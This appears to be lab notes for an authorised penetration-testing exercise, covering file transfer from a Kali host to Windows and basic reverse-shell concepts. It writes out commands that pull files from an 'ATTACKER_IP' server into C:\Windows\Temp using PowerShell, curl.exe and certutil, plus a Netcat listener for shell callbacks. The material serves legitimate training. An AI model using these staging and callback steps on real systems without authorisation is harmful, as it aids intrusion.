# Windows File Transfer and Shells

## Objective

Transfer authorised assessment tools or files between Kali and Windows, verify integrity, and understand the difference between a listening service, a successful transfer and an interactive shell.

## 1. Before transferring

Confirm:
- The target can reach the attack host over the VPN.
- The correct VPN interface and address are selected.
- The required port is reachable.
- The destination directory is writable by the process identity.
- The file is appropriate for the target architecture and OS.
- The transfer method is permitted by the lab scope.

Use ip -br addr or ip route get TARGET on Kali to identify the interface/address used to reach the target.

## 2. Serve a file from Kali

From the directory containing the file:

~~~bash
python3 -m http.server 8000 --bind 0.0.0.0
~~~

This serves files for download; the standard Python HTTP server does not provide an upload endpoint.

Verify the local server first:

~~~bash
curl -I http://127.0.0.1:8000/FILENAME
~~~

A HEAD response tests headers only. It does not download the body. Watch the server log for a request from the target.

## 3. Download from Windows

PowerShell:

~~~powershell
Invoke-WebRequest -Uri 'http://ATTACKER_IP:8000/FILENAME' -OutFile 'C:\Windows\Temp\FILENAME'
~~~

Windows curl:

~~~cmd
curl.exe --fail --show-error --location --output C:\Windows\Temp\FILENAME http://ATTACKER_IP:8000/FILENAME
~~~

Certutil:

~~~cmd
certutil.exe -urlcache -split -f http://ATTACKER_IP:8000/FILENAME C:\Windows\Temp\FILENAME
~~~

Certutil syntax and availability vary by Windows version and policy. Do not interpret a generic completion message as proof that the intended file exists.

## 4. Verify the transfer

On Windows:

~~~cmd
dir C:\Windows\Temp\FILENAME
certutil.exe -hashfile C:\Windows\Temp\FILENAME SHA256
~~~

On Kali:

~~~bash
sha256sum FILENAME
~~~

Compare hashes. An HTTP 200 response confirms that the server returned a successful response, not that the client saved the complete file to the intended path.

If a file is missing:
- Inspect the actual command and quoting.
- Check the HTTP method in the server log (GET retrieves a body; HEAD retrieves headers).
- Check the destination path and write permissions.
- Check the command's exit code and error output.
- Check whether endpoint protection or application control blocked/quarantined the file.
- Re-check the file immediately after transfer.

Do not assume Defender caused deletion without checking its event history.

## 5. Alternative transfer paths

Depending on the target and permitted network path:
- SMB share from the attack host or another accessible server.
- Existing FTP service.
- PowerShell web requests.
- Built-in certutil URL retrieval.
- Base64 text transfer for small files only.

Base64 is inefficient for large binaries and can be corrupted by terminal wrapping or quoting. Verify decoded file size and hash.

## 6. Shell and listener basics

A listener being open does not prove a payload executed or a callback succeeded.

For a lab callback:
1. Confirm the target can route to the chosen VPN address.
2. Confirm the listener is bound to the intended interface.
3. Confirm the target process can execute the client-side component.
4. Confirm endpoint protection or application control has not blocked it.
5. Check network logs and target process/output.
6. Verify the identity with whoami after a session arrives.

On Kali, a common Netcat listener format is:

~~~bash
nc -lvnp 4444
~~~

The target callback address must be the attack-host VPN address reachable from the target, not necessarily the Wi-Fi/LAN address or 127.0.0.1.

## 7. Shell quality and limitations

A shell may be:
- A one-shot command execution result.
- A non-interactive command channel.
- A basic reverse shell.
- A fully interactive remote session.

Do not assume that an interactive prompt means a stable TTY or that Ctrl-C is safe. Understand whether the client process, listener or target process will be interrupted.

## References

- [Python http.server](https://docs.python.org/3/library/http.server.html)
- [Microsoft - curl command](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/curl)
- [Microsoft - certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [Microsoft - Invoke-WebRequest](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-webrequest)
